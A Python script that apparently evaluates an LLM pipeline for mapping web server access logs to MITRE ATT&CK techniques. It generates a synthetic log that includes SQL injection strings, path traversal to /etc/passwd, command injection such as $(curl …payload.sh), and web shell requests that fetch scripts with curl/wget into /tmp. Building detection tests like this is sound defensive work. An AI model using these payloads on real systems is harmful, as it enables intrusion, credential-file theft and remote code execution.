#!/usr/bin/env python3
"""Generate and run a Web Server Access Log full-pipeline preview.

The setup mirrors the LOG full pipeline used for OpenSSH/Windows:
raw logs + hints -> translator -> action extractor -> candidate search -> validator.
Only the Full Pipeline metric is produced for this preview.
"""

import argparse
import csv
import json
import random
import re
from collections import Counter
from datetime import datetime, timedelta, timezone
from pathlib import Path
from typing import Dict, List, Set

import faiss
from sentence_transformers import SentenceTransformer

from run_full_pipeline_model_comparison import (
    BASE_OUT_DIR,
    EMBED_MODEL_NAME,
    INDEX_PATH,
    aggregate_action_candidates,
    append_jsonl,
    call_json,
    clean_set,
    clean_ttp,
    load_meta,
    load_technique_meta,
    mask_log_entities_safe,
    model_slug,
    read_existing_ids,
    score,
    search,
    validate,
    write_jsonl,
)


ROOT = Path(__file__).resolve().parents[3]
WEB_LOG = ROOT / "daat/web_server_access_2k.log"
PREVIEW_DIR = ROOT / "experiments/ablation/web_access_log_preview"
WEB_WAZUH = PREVIEW_DIR / "web_access_wazuh_preview.json"
WEB_GOLD = PREVIEW_DIR / "web_access_gold_preview.jsonl"


WEB_TRANSLATOR_PROMPT = """You are a web server access log translator.
Convert raw Apache/Nginx access log lines into concise factual evidence for ATT&CK mapping.

Rules:
1. Output chronological evidence bullets only.
2. Preserve source IP, HTTP method, URI/path/query, status code, response size, referer, user-agent, line number, and tag when present.
3. Keep attack-relevant web evidence:
   - path or vulnerability scanning such as /admin, /.env, /.git, phpMyAdmin, Nuclei, Nikto, sqlmap, zgrab.
   - SQL injection strings such as UNION SELECT, OR 1=1, SLEEP, sqlmap.
   - path traversal or LFI strings such as ../, %2e%2e, /etc/passwd, win.ini.
   - command injection strings such as ;id, |whoami, &&cat, $(curl), /bin/sh.
   - repeated POST /login failures across users from the same IP.
   - file upload of executable web files such as .php, .jsp, .aspx.
   - access to web shell paths with cmd/c parameters such as whoami, id, cat, curl, wget.
   - periodic HTTP check-in/beacon-like requests.
4. Keep suspicious URI/query strings verbatim. Do not replace them with generic web request text.
5. Ignore ordinary browsing, static assets, single normal /login requests, normal search-engine crawlers, and every line tagged tag=normal.
6. For login brute force evidence, keep only explicit repeated 401 POST /login failures from the same source; ignore successful 200/302 and normal login pages.
7. Do not infer compromise, malware, or MITRE IDs.
8. The "context" value must be one JSON string. Do not output markdown or extra text.

Output a single JSON object with exactly this schema:
{{"context":"- evidence bullet 1\\n- evidence bullet 2"}}

### DETECTION HINTS
{hints}

### RAW LOGS
{logs}
"""


WEB_ACTION_EXTRACTOR_PROMPT = """You are a web access log behavior extractor.
Extract concrete web attack or adversary behaviors from translated log evidence.

Rules:
1. Each action must describe one observable behavior that can support ATT&CK mapping.
2. Preserve source IP, HTTP method, URI/path/query, status code, user-agent, response size, line number, and repeated pattern.
3. Extract one short action per behavior:
   - web vulnerability scanning or path enumeration.
   - SQL injection attempts against public-facing endpoints.
   - path traversal or local file inclusion attempts.
   - command injection attempts through HTTP parameters.
   - repeated web login failures or credential stuffing pattern.
   - upload or transfer of executable web files.
   - web shell access with command execution parameters.
   - periodic HTTP check-in or beacon-like web traffic.
4. Distinguish attempts from successful HTTP 200/201 activity when visible.
5. Use canonical short behavior phrases when evidence is present:
   - "web vulnerability scanning using <tool> against multiple sensitive paths".
   - "SQL injection attempt against a public web application endpoint".
   - "path traversal or local file inclusion attempt against a public web application endpoint".
   - "command injection attempt through an HTTP parameter".
   - "repeated failed web login attempts against multiple accounts from one source IP".
   - "web shell upload and command execution through an uploaded .php/.jsp/.aspx file".
   - "HTTP payload transfer using curl or wget through a web shell or command parameter".
   - "periodic HTTP check-in requests to a web endpoint".
6. Do not extract normal browsing, static assets, isolated normal /login requests, or benign crawlers.
7. Do not extract any behavior from tag=normal lines.
8. Do not describe SQL injection or path traversal payloads as vulnerability scanning; extract them as exploitation attempts only.
9. Do not infer Valid Accounts, data theft, C2, or successful compromise unless explicit log evidence supports it.
10. Do not output MITRE IDs or technique names.

Output a single JSON object with exactly this schema:
{{"actions":["...","..."]}}

Log evidence:
<<<{context}>>>
"""


WEB_VALIDATOR_PROMPT = """You are a web intrusion forensic evidence auditor.

Task:
Analyze the provided "Log Narrative" or "Log Evidence" and the "Candidate List" of MITRE ATT&CK techniques.
Select only techniques supported by concrete web server access log evidence.

Decision rules:
1. Vulnerability/path scanning with tools such as Nuclei, Nikto, zgrab, sqlmap, or at least three sensitive paths supports Active Scanning when candidates are present.
2. SQL injection, path traversal/LFI, or command injection requests against public web endpoints support Exploit Public-Facing Application when candidates are present.
3. Repeated POST /login failures support Brute Force only when at least ten failures or a clear multi-account burst from one source is visible; do not infer Valid Accounts unless successful authenticated access is explicit.
4. Upload of executable web files plus later requests to the uploaded file can support Web Shell if command parameters are visible.
5. Web shell requests with cmd/c parameters such as whoami, id, cat, curl, or wget support command execution through a web shell when candidates are present.
6. HTTP download or upload of executable payloads can support Ingress Tool Transfer when explicit in URI/query or command parameter.
7. Periodic HTTP check-in requests can support Web Protocols only when beacon-like repetition is visible.
8. Large downloads alone are weak evidence; do not select exfiltration without sensitive-path and volume evidence.
9. Do not select a candidate when the reason would be "no evidence", "potential", "normal", or only a single benign request.
10. Reasons must cite concrete source IP, method, URI/query, status code, user-agent, line number, or repeated pattern.
11. Forbidden mappings:
   - Do not map pure path enumeration such as /.env, /.git, /wp-login.php, /phpinfo.php to T1190 unless an exploit payload is visible.
   - Do not map SQL injection or path traversal payloads to scanning; map them to T1190 only.
   - Do not map command injection to Web Shell unless an uploaded .php/.jsp/.aspx shell path is visible.
   - Do not map normal /login, /contact, or static asset traffic to T1110, T1190, T1105, or T1505.003.
   - Do not map T1110.004 unless credential stuffing with known credential reuse is explicit; repeated failures alone should be T1110.

Preferred mappings when candidate is present:
- web vulnerability/path scanning -> T1595.
- SQL injection, path traversal/LFI, command injection attempt against a public web app -> T1190.
- repeated web login failures / credential attempts -> T1110, or T1110.004 if credential stuffing is explicit.
- uploaded .php/.jsp/.aspx shell and command requests -> T1505.003.
- whoami/id/cat/curl/wget executed through web shell or command injection -> T1059.
- payload transfer with curl/wget/upload/download -> T1105.
- periodic HTTP check-in/beaconing -> T1071.001.

Output Format (Strict JSON):
Return a JSON object with a single key "final_ttp_list".
The list should contain objects with "technique_id" and "reason", ordered from highest confidence to lowest.

DO NOT output any text outside the JSON object.
"""


def apache_line(ip: str, dt: datetime, method: str, uri: str, status: int, size: int, referer: str, ua: str, line_no: int, tag: str) -> str:
    stamp = dt.strftime("%d/%b/%Y:%H:%M:%S +0000")
    return f'{ip} - - [{stamp}] "{method} {uri} HTTP/1.1" {status} {size} "{referer}" "{ua}" line={line_no} tag={tag}'


def add_event(events: dict, line_no: int, ip: str, method: str, uri: str, status: int, size: int, ua: str, tag: str, referer: str = "-") -> None:
    events[line_no] = (ip, method, uri, status, size, referer, ua, tag)


def generate_log() -> None:
    random.seed(20260602)
    WEB_LOG.parent.mkdir(parents=True, exist_ok=True)
    normal_ips = ["198.51.100.10", "198.51.100.11", "203.0.113.21", "203.0.113.22", "192.0.2.31", "192.0.2.32"]
    normal_uas = [
        "Mozilla/5.0 Chrome/125.0",
        "Mozilla/5.0 Firefox/126.0",
        "Mozilla/5.0 Safari/605.1.15",
        "Googlebot/2.1 (+http://www.google.com/bot.html)",
    ]
    normal_paths = ["/", "/index.html", "/products", "/pricing", "/about", "/contact", "/assets/app.css", "/assets/app.js", "/api/v1/status", "/login"]
    events = {}

    # First ten 50-line windows contain the evaluated attack evidence.
    for offset, path in enumerate(["/admin", "/wp-login.php", "/phpmyadmin/", "/.env", "/.git/config", "/server-status", "/actuator/env"], start=8):
        add_event(events, offset, "45.83.64.12", "GET", path, random.choice([403, 404]), 420, "Nuclei/v3.2.0", "scan")
    for offset, uri in enumerate(["/product?id=1' OR '1'='1", "/product?id=1 UNION SELECT username,password FROM users--", "/search?q=%27%20OR%201=1--"], start=66):
        add_event(events, offset, "185.220.101.44", "GET", uri, random.choice([403, 500, 200]), 1100, "sqlmap/1.7.12", "sqli")
    for offset, uri in enumerate(["/download?file=../../../../etc/passwd", "/view?template=..%2f..%2f..%2fwindows%2fwin.ini", "/static/%2e%2e/%2e%2e/etc/passwd"], start=112):
        add_event(events, offset, "91.234.99.10", "GET", uri, random.choice([403, 200]), 880, "curl/8.1.2", "traversal")
    for offset, uri in enumerate(["/ping?host=127.0.0.1;id", "/ping?host=127.0.0.1|whoami", "/api/diag?target=$(curl%20http://203.0.113.200/payload.sh)", "/cgi-bin/status?cmd=/bin/sh+-c+id"], start=154):
        add_event(events, offset, "203.0.113.88", "GET", uri, random.choice([200, 500, 403]), 950, "curl/7.88.1", "cmdinj")
    users = ["admin", "administrator", "root", "test", "backup", "oracle", "svc_app", "webmaster", "guest", "support"]
    for i in range(30):
        status = 401 if i < 27 else 302
        add_event(events, 205 + i, "103.99.0.122", "POST", f"/login username={users[i % len(users)]}", status, 512 if status == 401 else 1280, "Mozilla/5.0 Hydra", "bruteforce", "https://example.com/login")
    webshell_events = [
        ("POST", "/upload filename=invoice.php", 201, 1042),
        ("GET", "/uploads/invoice.php", 200, 256),
        ("POST", "/uploads/invoice.php?cmd=whoami", 200, 96),
        ("POST", "/uploads/invoice.php?cmd=id", 200, 84),
        ("POST", "/uploads/invoice.php?cmd=cat%20/etc/passwd", 200, 2048),
        ("POST", "/uploads/invoice.php?cmd=curl%20http://203.0.113.200/a.sh%20-o%20/tmp/a.sh", 200, 128),
    ]
    for offset, (method, uri, status, size) in enumerate(webshell_events, start=265):
        add_event(events, offset, "198.51.100.77", method, uri, status, size, "Mozilla/5.0", "webshell")
    for i in range(10):
        add_event(events, 320 + i * 2, "192.0.2.200", "GET", f"/api/checkin?id=host42&seq={i}", 200, random.randint(48, 96), "Go-http-client/1.1", "beacon")
    for offset, path in enumerate(["/.env", "/.git/config", "/vendor/phpunit/phpunit.xml", "/wp-login.php"], start=365):
        add_event(events, offset, "185.220.101.45", "GET", path, random.choice([403, 404]), 420, "Nuclei/v3.2.0", "scanner")
    jsp_events = [
        ("POST", "/admin/editor/upload filename=cmd.jsp", 201, 833),
        ("GET", "/admin/editor/uploads/cmd.jsp?c=whoami", 200, 97),
        ("GET", "/admin/editor/uploads/cmd.jsp?c=wget%20http://185.220.101.44/lin.sh%20-O%20/tmp/lin.sh", 200, 120),
    ]
    for offset, (method, uri, status, size) in enumerate(jsp_events, start=410):
        add_event(events, offset, "45.155.205.233", method, uri, status, size, "Mozilla/5.0", "jsp_shell")
    for offset, path in enumerate(["/vendor/phpunit/phpunit.xml", "/api/.env", "/owa/auth/logon.aspx", "/cgi-bin/test.cgi", "/phpinfo.php"], start=462):
        add_event(events, offset, "91.234.99.11", "GET", path, random.choice([403, 404, 500]), 440, "Nikto/2.5.0", "scanner")

    # Additional realistic but unevaluated noise/attack-like events after line 500.
    for line_no in [720, 721, 722, 930, 1180, 1420, 1666, 1888]:
        add_event(events, line_no, "185.220.101.45", "GET", random.choice(["/.env", "/admin", "/wp-login.php", "/download?file=../../etc/passwd"]), random.choice([403, 404]), 400, "zgrab/0.x", "background_scan")

    start = datetime(2026, 6, 2, 0, 0, 3, tzinfo=timezone.utc)
    lines = []
    for line_no in range(1, 2001):
        dt = start + timedelta(seconds=line_no * 7)
        if line_no in events:
            args = events[line_no]
        else:
            method = random.choices(["GET", "POST", "HEAD"], weights=[78, 17, 5])[0]
            path = random.choice(normal_paths)
            if method == "POST" and path not in {"/login", "/contact"}:
                path = random.choice(["/login", "/contact"])
            status = random.choices([200, 200, 200, 301, 302, 304, 401, 403, 404, 500], weights=[55, 20, 8, 3, 2, 5, 1, 1, 4, 1])[0]
            size = 0 if method == "HEAD" else random.randint(180, 12000)
            args = (random.choice(normal_ips), method, path, status, size, random.choice(["-", "https://example.com/", "https://example.com/products"]), random.choice(normal_uas), "normal")
        ip, method, uri, status, size, referer, ua, tag = args
        lines.append(apache_line(ip, dt, method, uri, status, size, referer, ua, line_no, tag))
    WEB_LOG.write_text("\n".join(lines) + "\n", encoding="utf-8")


def parse_tag(line: str) -> str:
    match = re.search(r" tag=([^ ]+)$", line)
    return match.group(1) if match else ""


def gold_for_lines(lines: List[str]) -> Set[str]:
    tags = {parse_tag(line) for line in lines}
    ttps = set()
    if tags & {"scan", "scanner", "background_scan"}:
        ttps.update({"T1595", "T1595.002"})
    if "sqli" in tags or "traversal" in tags or "cmdinj" in tags:
        ttps.add("T1190")
    if "cmdinj" in tags:
        ttps.update({"T1059", "T1105"})
    if "bruteforce" in tags:
        ttps.add("T1110")
    if tags & {"webshell", "jsp_shell"}:
        ttps.update({"T1505.003", "T1059", "T1105"})
    if "beacon" in tags:
        ttps.update({"T1071.001", "T1105"})
    return ttps


def build_preview_inputs(batch_size: int, num_batches: int) -> None:
    PREVIEW_DIR.mkdir(parents=True, exist_ok=True)
    lines = [line for line in WEB_LOG.read_text(encoding="utf-8").splitlines() if line.strip()]
    batches = []
    with WEB_GOLD.open("w", encoding="utf-8") as gold_file:
        for idx in range(num_batches):
            start = idx * batch_size
            chunk = lines[start : start + batch_size]
            if not chunk:
                break
            batch_id = idx + 1
            tag_counts = Counter(parse_tag(line) for line in chunk)
            hints = [{"description": f"{tag}: {count} access log lines"} for tag, count in tag_counts.items() if tag and tag != "normal"]
            batches.append(
                {
                    "batch_id": batch_id,
                    "start_line": start + 1,
                    "end_line": start + len(chunk),
                    "window_group": f"web_access_preview_{batch_id}",
                    "input_logs": chunk,
                    "wazuh_analysis": hints,
                }
            )
            gold_file.write(
                json.dumps(
                    {
                        "id": batch_id,
                        "gold_ttps": sorted(gold_for_lines(chunk)),
                        "note": "Deterministic preview gold from synthetic web access log attack tags; requires human review.",
                    },
                    ensure_ascii=False,
                )
                + "\n"
            )
    WEB_WAZUH.write_text(json.dumps(batches, ensure_ascii=False, indent=2), encoding="utf-8")


def load_gold(path: Path) -> Dict[str, Set[str]]:
    gold = {}
    with path.open("r", encoding="utf-8") as f:
        for line in f:
            if not line.strip():
                continue
            obj = json.loads(line)
            gold[str(obj["id"])] = {clean_ttp(tid) for tid in obj.get("gold_ttps", []) if clean_ttp(tid)}
    return gold


def run_full_pipeline(model: str, run_tag: str) -> Path:
    index = faiss.read_index(str(INDEX_PATH))
    meta = load_meta()
    embedder = SentenceTransformer(EMBED_MODEL_NAME)
    id2name = load_technique_meta()

    out_dir = BASE_OUT_DIR / f"{model_slug(model)}_{run_tag}" / "LOG"
    context_path = out_dir / "intermediate/web_context_action.jsonl"
    action_cands_path = out_dir / "intermediate/web_action_candidates.jsonl"
    cands_path = out_dir / "intermediate/web_candidates_set.jsonl"
    pred_path = out_dir / "predictions/web_full.jsonl"
    metrics_path = out_dir / "results/metrics.csv"

    gold = load_gold(WEB_GOLD)
    gold_ids = [int(item_id) for item_id in gold.keys()]
    batches = {int(obj["batch_id"]): obj for obj in json.load(WEB_WAZUH.open("r", encoding="utf-8"))}

    processed = read_existing_ids(context_path, "batch_id")
    for batch_id in gold_ids:
        if batch_id in processed:
            continue
        batch = batches[batch_id]
        logs = "\n".join(batch.get("input_logs", []))
        hints = "\n".join(f"- {item.get('description', 'N/A')}" for item in batch.get("wazuh_analysis", [])) or "None."
        try:
            translated = call_json(model, WEB_TRANSLATOR_PROMPT.format(logs=logs, hints=hints), num_predict=1536)
            translation_error = ""
        except Exception as exc:
            translated = {}
            translation_error = str(exc)
        context = str(translated.get("context") or "")
        try:
            extracted = call_json(model, WEB_ACTION_EXTRACTOR_PROMPT.format(context=context), num_predict=1536)
            extraction_error = ""
        except Exception as exc:
            extracted = {}
            extraction_error = str(exc)
        actions = extracted.get("actions", [])
        if not isinstance(actions, list):
            actions = []
        actions = [str(action).strip() for action in actions if str(action).strip()]
        row = {
            "batch_id": batch_id,
            "start_line": batch.get("start_line"),
            "end_line": batch.get("end_line"),
            "window_group": batch.get("window_group"),
            "llm_context": context,
            "llm_actions": list(dict.fromkeys(actions)),
        }
        if translation_error:
            row["translation_error"] = translation_error
        if extraction_error:
            row["extraction_error"] = extraction_error
        append_jsonl(context_path, row)
        print(f"[{model}] WEB translator+extractor batch={batch_id} actions={len(actions)}", flush=True)

    action_rows = []
    with context_path.open("r", encoding="utf-8") as f:
        for line in f:
            if not line.strip():
                continue
            obj = json.loads(line)
            batch_id = int(obj["batch_id"])
            if batch_id not in gold_ids:
                continue
            for action_idx, action_text in enumerate(obj.get("llm_actions", []), start=1):
                masked = mask_log_entities_safe(action_text)
                top_k = search(index, meta, embedder, masked, top_k=5)
                vote = dict(Counter(clean_ttp(item.get("technique_id")) for item in top_k if clean_ttp(item.get("technique_id"))))
                action_rows.append(
                    {
                        "batch_id": batch_id,
                        "action_idx": action_idx,
                        "action_text": action_text,
                        "action_masked": masked,
                        "top_k": top_k,
                        "vote": vote,
                    }
                )
    write_jsonl(action_cands_path, action_rows)
    batch_cands: Dict[int, List[dict]] = {}
    for row in action_rows:
        batch_cands.setdefault(int(row["batch_id"]), []).append(row)
    cand_rows = []
    for batch_id in gold_ids:
        scores, ranked = aggregate_action_candidates(batch_cands.get(batch_id, []), top_n=10)
        cand_rows.append({"batch_id": batch_id, "technique_scores": scores, "ranked_techniques": ranked})
    write_jsonl(cands_path, cand_rows)

    preds = []
    processed_preds = read_existing_ids(pred_path, "id")
    if pred_path.exists():
        with pred_path.open("r", encoding="utf-8") as f:
            preds = [json.loads(line) for line in f if line.strip()]
    contexts = {}
    with context_path.open("r", encoding="utf-8") as f:
        for line in f:
            if line.strip():
                obj = json.loads(line)
                contexts[int(obj["batch_id"])] = obj.get("llm_context", "")
    for cand in cand_rows:
        batch_id = int(cand["batch_id"])
        if batch_id in processed_preds:
            continue
        try:
            final = validate(model, WEB_VALIDATOR_PROMPT, "Log Narrative", contexts.get(batch_id, ""), cand.get("ranked_techniques", []), id2name)
            validation_error = ""
        except Exception as exc:
            final = []
            validation_error = str(exc)
        pred_ttps = [clean_ttp(item.get("technique_id")) for item in final if isinstance(item, dict) and clean_ttp(item.get("technique_id"))]
        row = {"id": batch_id, "pred_ttps": pred_ttps, "validated_ttp_list": final}
        if validation_error:
            row["validation_error"] = validation_error
        preds.append(row)
        append_jsonl(pred_path, row)
        print(f"[{model}] WEB validator batch={batch_id} pred={len(pred_ttps)}", flush=True)

    pred_map = {str(row["id"]): clean_set(row.get("pred_ttps", [])) for row in preds}
    rows = [{"dataset": "WEB_LOG", "model": model, "method": "Full Pipeline", **score(gold, pred_map)}]
    metrics_path.parent.mkdir(parents=True, exist_ok=True)
    with metrics_path.open("w", encoding="utf-8", newline="") as f:
        writer = csv.DictWriter(f, fieldnames=list(rows[0].keys()))
        writer.writeheader()
        writer.writerows(rows)
    return metrics_path


def main() -> None:
    parser = argparse.ArgumentParser(description="Run Web Access LOG full-pipeline preview.")
    parser.add_argument("--model", default="llama3.1:8b")
    parser.add_argument("--run-tag", default="web_access_log_preview")
    parser.add_argument("--batch-size", type=int, default=50)
    parser.add_argument("--num-batches", type=int, default=10)
    args = parser.parse_args()
    generate_log()
    build_preview_inputs(args.batch_size, args.num_batches)
    metrics_path = run_full_pipeline(args.model, args.run_tag)
    print(f"[OK] wrote {metrics_path}", flush=True)


if __name__ == "__main__":
    main()
